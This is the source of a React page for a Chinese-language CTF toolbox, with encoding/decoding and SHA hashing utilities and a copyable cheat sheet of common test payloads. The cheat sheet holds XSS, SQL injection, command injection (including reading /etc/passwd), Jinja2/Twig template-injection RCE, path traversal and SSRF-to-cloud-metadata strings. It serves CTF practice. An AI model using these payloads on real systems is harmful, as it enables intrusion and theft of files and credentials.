'use client';

import { useState } from 'react';
import { Check, Copy, Hash, Terminal, Wand2 } from 'lucide-react';
import { AppShell } from '@/components/AppShell';
import { Badge } from '@/components/ui/Badge';
import { Button } from '@/components/ui/Button';
import { Card, CardBody, CardHeader } from '@/components/ui/Card';
import { cn } from '@/lib/cn';

type Cipher = 'base64' | 'url' | 'hex' | 'rot13';
type HashAlgo = 'SHA-1' | 'SHA-256' | 'SHA-384' | 'SHA-512';

const CIPHERS: { value: Cipher; label: string }[] = [
  { value: 'base64', label: 'Base64' },
  { value: 'url', label: 'URL 编码' },
  { value: 'hex', label: 'Hex' },
  { value: 'rot13', label: 'ROT13' },
];

const HASHES: HashAlgo[] = ['SHA-1', 'SHA-256', 'SHA-384', 'SHA-512'];

const PAYLOADS: { category: string; items: { name: string; payload: string }[] }[] = [
  {
    category: 'XSS',
    items: [
      { name: '基础弹窗', payload: '<script>alert(1)</script>' },
      { name: '事件触发', payload: '<img src=x onerror=alert(1)>' },
      { name: 'SVG 向量', payload: '<svg onload=alert(1)>' },
      { name: '绕过双引号', payload: '\"><script>alert(1)</script>' },
    ],
  },
  {
    category: 'SQL 注入',
    items: [
      { name: '单引号探测', payload: "' OR '1'='1' -- " },
      { name: '万能密码', payload: "admin' -- " },
      { name: '联合查询', payload: "' UNION SELECT NULL,NULL,NULL-- -" },
      { name: '时间盲注', payload: "1' AND SLEEP(5)-- -" },
    ],
  },
  {
    category: '命令注入',
    items: [
      { name: '分号拼接', payload: '; id' },
      { name: '管道拼接', payload: '| whoami' },
      { name: '换行绕过', payload: '%0a id' },
      { name: '命令替换', payload: '$(cat /etc/passwd)' },
    ],
  },
  {
    category: 'SSTI',
    items: [
      { name: 'Jinja2 基础', payload: '{{7*7}}' },
      { name: 'Jinja2 RCE', payload: "{{config.__class__.__init__.__globals__['os'].popen('id').read()}}" },
      { name: 'Twig 探测', payload: '{{_self.env.registerUndefinedFilterCallback("exec")}}' },
    ],
  },
  {
    category: '路径穿越',
    items: [
      { name: 'Linux 基础', payload: '../../../../etc/passwd' },
      { name: 'URL 编码', payload: '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd' },
      { name: 'Windows', payload: '..\\..\\..\\windows\\win.ini' },
      { name: '双重编码', payload: '..%252f..%252f..%252fetc%252fpasswd' },
    ],
  },
  {
    category: 'SSRF',
    items: [
      { name: '本地回环', payload: 'http://127.0.0.1/' },
      { name: '元数据', payload: 'http://169.254.169.254/latest/meta-data/' },
      { name: 'DNS 重绑定', payload: 'http://127.0.0.1.nip.io/' },
    ],
  },
];

function utf8ToBytes(text: string): Uint8Array<ArrayBuffer> {
  const encoded = new TextEncoder().encode(text);
  const copy = new Uint8Array(encoded.byteLength);
  copy.set(encoded);
  return copy;
}

function bytesToUtf8(bytes: Uint8Array): string {
  return new TextDecoder().decode(bytes);
}

function base64Encode(text: string): string {
  const bytes = utf8ToBytes(text);
  let binary = '';
  for (let i = 0; i < bytes.length; i += 1) {
    binary += String.fromCharCode(bytes[i]);
  }
  return btoa(binary);
}

function base64Decode(text: string): string {
  const binary = atob(text.trim());
  const bytes = new Uint8Array(binary.length);
  for (let i = 0; i < binary.length; i += 1) {
    bytes[i] = binary.charCodeAt(i);
  }
  return bytesToUtf8(bytes);
}

function hexEncode(text: string): string {
  return Array.from(utf8ToBytes(text))
    .map((b) => b.toString(16).padStart(2, '0'))
    .join('');
}

function hexDecode(text: string): string {
  const clean = text.replace(/\s+/g, '');
  const bytes = new Uint8Array(clean.length / 2);
  for (let i = 0; i < bytes.length; i += 1) {
    bytes[i] = parseInt(clean.slice(i * 2, i * 2 + 2), 16);
  }
  return bytesToUtf8(bytes);
}

function rot13(text: string): string {
  return text.replace(/[a-zA-Z]/g, (ch) => {
    const base = ch <= 'Z' ? 65 : 97;
    return String.fromCharCode(((ch.charCodeAt(0) - base + 13) % 26) + base);
  });
}

function applyCipher(text: string, cipher: Cipher, mode: 'encode' | 'decode'): string {
  try {
    switch (cipher) {
      case 'base64':
        return mode === 'encode' ? base64Encode(text) : base64Decode(text);
      case 'url':
        return mode === 'encode' ? encodeURIComponent(text) : decodeURIComponent(text);
      case 'hex':
        return mode === 'encode' ? hexEncode(text) : hexDecode(text);
      case 'rot13':
        return rot13(text);
      default:
        return '';
    }
  } catch {
    return '（解码失败：输入不是合法的该格式）';
  }
}

function CopyButton({ text }: { text: string }) {
  const [copied, setCopied] = useState(false);
  const copy = async () => {
    try {
      await navigator.clipboard.writeText(text);
    } catch {
      const ta = document.createElement('textarea');
      ta.value = text;
      document.body.appendChild(ta);
      ta.select();
      document.execCommand('copy');
      document.body.removeChild(ta);
    }
    setCopied(true);
    window.setTimeout(() => setCopied(false), 1200);
  };
  return (
    <Button type="button" variant="ghost" size="sm" onClick={copy}>
      {copied ? <Check className="h-3.5 w-3.5 text-ok-dim" /> : <Copy className="h-3.5 w-3.5" />}
      {copied ? '已复制' : '复制'}
    </Button>
  );
}

function CipherCard() {
  const [cipher, setCipher] = useState<Cipher>('base64');
  const [input, setInput] = useState('');
  const [output, setOutput] = useState('');

  return (
    <Card>
      <CardHeader
        title="编码 / 解码"
        description="Base64、URL、Hex、ROT13，数据仅在浏览器本地计算"
        action={
          <div className="flex flex-wrap gap-1.5">
            {CIPHERS.map((c) => (
              <button
                key={c.value}
                type="button"
                onClick={() => {
                  setCipher(c.value);
                  setOutput('');
                }}
                className={cn(
                  'rounded-md border px-2.5 py-1 text-xs transition-colors',
                  cipher === c.value
                    ? 'border-accent/40 bg-accent/10 text-accent-dim'
                    : 'border-line bg-ink-800 text-slate-400 hover:text-slate-200'
                )}
              >
                {c.label}
              </button>
            ))}
          </div>
        }
      />
      <CardBody className="space-y-3">
        <textarea
          value={input}
          onChange={(e) => setInput(e.target.value)}
          placeholder="输入原文..."
          rows={4}
          className="mono w-full rounded-lg border border-line bg-ink-950 px-3 py-2 text-sm text-slate-100 placeholder:text-slate-500 focus:border-accent/70 focus:outline-none focus:ring-2 focus:ring-accent/25"
        />
        <div className="flex flex-wrap gap-2">
          <Button size="sm" onClick={() => setOutput(applyCipher(input, cipher, 'encode'))}>
            编码
          </Button>
          <Button
            size="sm"
            variant="secondary"
            onClick={() => setOutput(applyCipher(input, cipher, 'decode'))}
          >
            解码
          </Button>
          <Button size="sm" variant="ghost" onClick={() => setOutput('')}>
            清空
          </Button>
        </div>
        <div className="flex items-center justify-between gap-2">
          <span className="text-xs text-slate-400">结果</span>
          <CopyButton text={output} />
        </div>
        <textarea
          value={output}
          readOnly
          rows={4}
          placeholder="输出结果..."
          className="mono w-full rounded-lg border border-line bg-ink-950 px-3 py-2 text-sm text-accent-dim placeholder:text-slate-500"
        />
      </CardBody>
    </Card>
  );
}

function HashCard() {
  const [input, setInput] = useState('');
  const [algo, setAlgo] = useState<HashAlgo>('SHA-256');
  const [output, setOutput] = useState('');
  const [error, setError] = useState('');
  const [loading, setLoading] = useState(false);

  const digest = async () => {
    setError('');
    setLoading(true);
    try {
      if (!window.crypto?.subtle) {
        throw new Error('当前环境不支持 Web Crypto');
      }
      const buf = await window.crypto.subtle.digest(algo, utf8ToBytes(input));
      setOutput(Array.from(new Uint8Array(buf)).map((b) => b.toString(16).padStart(2, '0')).join(''));
    } catch (e) {
      setError(e instanceof Error ? e.message : '计算失败');
      setOutput('');
    } finally {
      setLoading(false);
    }
  };

  return (
    <Card>
      <CardHeader title="哈希计算" description="基于浏览器 Web Crypto 的摘要计算" />
      <CardBody className="space-y-3">
        <textarea
          value={input}
          onChange={(e) => setInput(e.target.value)}
          placeholder="输入需要计算哈希的内容..."
          rows={4}
          className="mono w-full rounded-lg border border-line bg-ink-950 px-3 py-2 text-sm text-slate-100 placeholder:text-slate-500 focus:border-accent/70 focus:outline-none focus:ring-2 focus:ring-accent/25"
        />
        <div className="flex flex-wrap items-center gap-2">
          {HASHES.map((h) => (
            <button
              key={h}
              type="button"
              onClick={() => {
                setAlgo(h);
                setOutput('');
              }}
              className={cn(
                'rounded-md border px-2.5 py-1 text-xs transition-colors',
                algo === h
                  ? 'border-accent/40 bg-accent/10 text-accent-dim'
                  : 'border-line bg-ink-800 text-slate-400 hover:text-slate-200'
              )}
            >
              {h}
            </button>
          ))}
          <Button size="sm" loading={loading} onClick={digest}>
            <Hash className="h-3.5 w-3.5" />
            计算
          </Button>
        </div>
        {error ? <p className="text-xs text-danger-dim">{error}</p> : null}
        <div className="flex items-center justify-between gap-2">
          <span className="text-xs text-slate-400">{algo} 结果</span>
          <CopyButton text={output} />
        </div>
        <textarea
          value={output}
          readOnly
          rows={3}
          placeholder="摘要结果..."
          className="mono w-full rounded-lg border border-line bg-ink-950 px-3 py-2 text-sm text-ok-dim placeholder:text-slate-500"
        />
      </CardBody>
    </Card>
  );
}

function PayloadCard() {
  return (
    <Card>
      <CardHeader title="Payload 速查" description="常用 CTF 测试向量，点击即可复制" />
      <CardBody className="space-y-5">
        {PAYLOADS.map((group) => (
          <div key={group.category}>
            <Badge tone="accent" className="mb-2">
              <Wand2 className="h-3 w-3" />
              {group.category}
            </Badge>
            <div className="space-y-1.5">
              {group.items.map((item) => (
                <div
                  key={item.name}
                  className="flex items-start justify-between gap-3 rounded-lg border border-line bg-ink-950/60 px-3 py-2"
                >
                  <div className="min-w-0">
                    <div className="text-xs text-slate-300">{item.name}</div>
                    <code className="mono mt-0.5 block break-all text-xs text-slate-400">
                      {item.payload}
                    </code>
                  </div>
                  <CopyButton text={item.payload} />
                </div>
              ))}
            </div>
          </div>
        ))}
      </CardBody>
    </Card>
  );
}

export default function ToolboxPage() {
  return (
    <AppShell>
      <div className="mx-auto max-w-6xl space-y-6">
        <header>
          <div className="flex items-center gap-2 text-slate-400">
            <Terminal className="h-4 w-4" />
            <span className="text-xs">CTF 工具箱</span>
          </div>
          <h1 className="mt-1 text-2xl font-bold text-slate-100">CTF 工具箱</h1>
          <p className="mt-1 text-sm text-slate-400">
            本地编码解码、哈希与常用 payload，全部在浏览器内完成，不经过后端。
          </p>
        </header>

        <div className="grid gap-6 xl:grid-cols-2">
          <CipherCard />
          <HashCard />
        </div>
        <PayloadCard />
      </div>
    </AppShell>
  );
}
